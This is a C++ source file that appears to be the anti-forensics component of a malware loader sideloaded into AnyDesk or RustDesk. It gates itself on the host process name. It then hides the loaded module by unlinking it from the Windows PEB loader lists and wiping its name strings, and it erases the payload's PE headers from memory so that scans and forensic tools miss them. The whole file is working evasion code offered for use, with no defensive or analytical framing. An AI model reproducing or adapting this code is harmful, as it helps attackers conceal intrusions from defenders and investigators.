/*
 * scrubber.cpp – Anti-forensics and startup safety checks.
 *
 * Safety:   The loader only activates when hosted inside AnyDesk.exe
 *           or RustDesk.exe.  Any other host process causes an
 *           immediate silent abort (IsAllowedHost returns false).
 *
 * Forensics: After the payload has executed we
 *   1. SecureZeroMemory every temporary buffer.
 *   2. Unlink our sideloaded module from the PEB's three loader lists.
 *   3. Erase the PE headers of the mapped payload image.
 */

#include "scrubber.h"
#include "ntdefs.h"

#include <algorithm>
#include <cctype>
#include <cstring>

/* ================================================================== */
/*  Internal helpers                                                   */
/* ================================================================== */

namespace {

/* Case-insensitive wide-string comparison (ASCII subset only).       */
bool WideIEquals(const wchar_t *a, const wchar_t *b)
{
    if (!a || !b) return false;
    for (; *a && *b; ++a, ++b) {
        if (towlower(*a) != towlower(*b))
            return false;
    }
    return *a == *b;
}

/* Extract just the filename from a full path.                        */
const wchar_t *FileNameOnly(const wchar_t *path)
{
    if (!path) return nullptr;
    const wchar_t *last = path;
    for (const wchar_t *p = path; *p; ++p) {
        if (*p == L'\\' || *p == L'/')
            last = p + 1;
    }
    return last;
}

/* Remove a doubly-linked LIST_ENTRY from its list.                   */
inline void UnlinkListEntry(PLIST_ENTRY entry)
{
    if (!entry || !entry->Flink || !entry->Blink)
        return;
    entry->Blink->Flink = entry->Flink;
    entry->Flink->Blink = entry->Blink;
    entry->Flink = entry;
    entry->Blink = entry;
}

} /* anonymous namespace */

/* ================================================================== */
/*  Public API                                                         */
/* ================================================================== */

namespace scrubber {

/* ------------------------------------------------------------------ */
/*  IsAllowedHost                                                      */
/* ------------------------------------------------------------------ */
bool IsAllowedHost()
{
    wchar_t exePath[MAX_PATH] = { 0 };
    if (GetModuleFileNameW(nullptr, exePath, MAX_PATH) == 0)
        return false;

    const wchar_t *exeName = FileNameOnly(exePath);
    if (!exeName)
        return false;

    if (WideIEquals(exeName, L"AnyDesk.exe"))
        return true;

    if (WideIEquals(exeName, L"RustDesk.exe"))
        return true;

    return false;
}

/* ------------------------------------------------------------------ */
/*  WipeBuffer                                                         */
/* ------------------------------------------------------------------ */
void WipeBuffer(PVOID buf, SIZE_T len, bool doFree)
{
    if (!buf || len == 0)
        return;

    /* Use SecureZeroMemory which cannot be optimised away.           */
    SecureZeroMemory(buf, len);

    if (doFree) {
        VirtualFree(buf, 0, MEM_RELEASE);
    }
}

/* ------------------------------------------------------------------ */
/*  UnlinkFromPeb                                                      */
/* ------------------------------------------------------------------ */
void UnlinkFromPeb(PVOID moduleBase)
{
    if (!moduleBase)
        moduleBase = GetModuleHandleA(nullptr);  /* fallback */

    /*
     * Walk the PEB → Ldr → InLoadOrderModuleList to find the entry
     * whose DllBase matches our module.  Then unlink it from all
     * three doubly-linked lists.
     */

    /* Obtain the PEB via the TEB (gs:[0x60] on x64).                */
#if defined(_M_X64) || defined(__x86_64__)
    PPEB pPeb = reinterpret_cast<PPEB>(__readgsqword(0x60));
#else
    PPEB pPeb = reinterpret_cast<PPEB>(__readfsdword(0x30));
#endif

    if (!pPeb || !pPeb->Ldr)
        return;

    PPEB_LDR_DATA ldr = pPeb->Ldr;
    PLIST_ENTRY head   = &ldr->InLoadOrderModuleList;
    PLIST_ENTRY curr   = head->Flink;

    while (curr && curr != head) {
        auto entry = reinterpret_cast<PLDR_DATA_TABLE_ENTRY_FULL>(curr);

        if (entry->DllBase == moduleBase) {
            /* Unlink from InLoadOrderLinks.                          */
            UnlinkListEntry(&entry->InLoadOrderLinks);

            /* Unlink from InMemoryOrderLinks.                        */
            UnlinkListEntry(&entry->InMemoryOrderLinks);

            /* Unlink from InInitializationOrderLinks.                */
            UnlinkListEntry(&entry->InInitializationOrderLinks);

            /* Unlink from LdrpHashTable (HashLinks).                 */
            UnlinkListEntry(&entry->HashLinks);

            /* Wipe the entry's name strings to defeat string scans.  */
            if (entry->FullDllName.Buffer && entry->FullDllName.Length) {
                SecureZeroMemory(entry->FullDllName.Buffer,
                                 entry->FullDllName.Length);
                entry->FullDllName.Length    = 0;
                entry->FullDllName.MaximumLength = 0;
            }
            if (entry->BaseDllName.Buffer && entry->BaseDllName.Length) {
                SecureZeroMemory(entry->BaseDllName.Buffer,
                                 entry->BaseDllName.Length);
                entry->BaseDllName.Length    = 0;
                entry->BaseDllName.MaximumLength = 0;
            }

            break;
        }

        curr = curr->Flink;
    }
}

/* ------------------------------------------------------------------ */
/*  EraseHeaders                                                       */
/* ------------------------------------------------------------------ */
void EraseHeaders(PVOID imageBase)
{
    if (!imageBase)
        return;

    auto pDos = reinterpret_cast<PIMAGE_DOS_HEADER>(imageBase);
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE)
        return;

    auto pNt = reinterpret_cast<PIMAGE_NT_HEADERS>(
        reinterpret_cast<uint8_t *>(imageBase) + pDos->e_lfanew);

    SIZE_T headerSize = pNt->OptionalHeader.SizeOfHeaders;

    /* Temporarily make the header region writable.                   */
    DWORD oldProt = 0;
    if (VirtualProtect(imageBase, headerSize, PAGE_READWRITE, &oldProt)) {
        SecureZeroMemory(imageBase, headerSize);
        /* Restore original protection. */
        VirtualProtect(imageBase, headerSize, oldProt, &oldProt);
    }
}

} /* namespace scrubber */
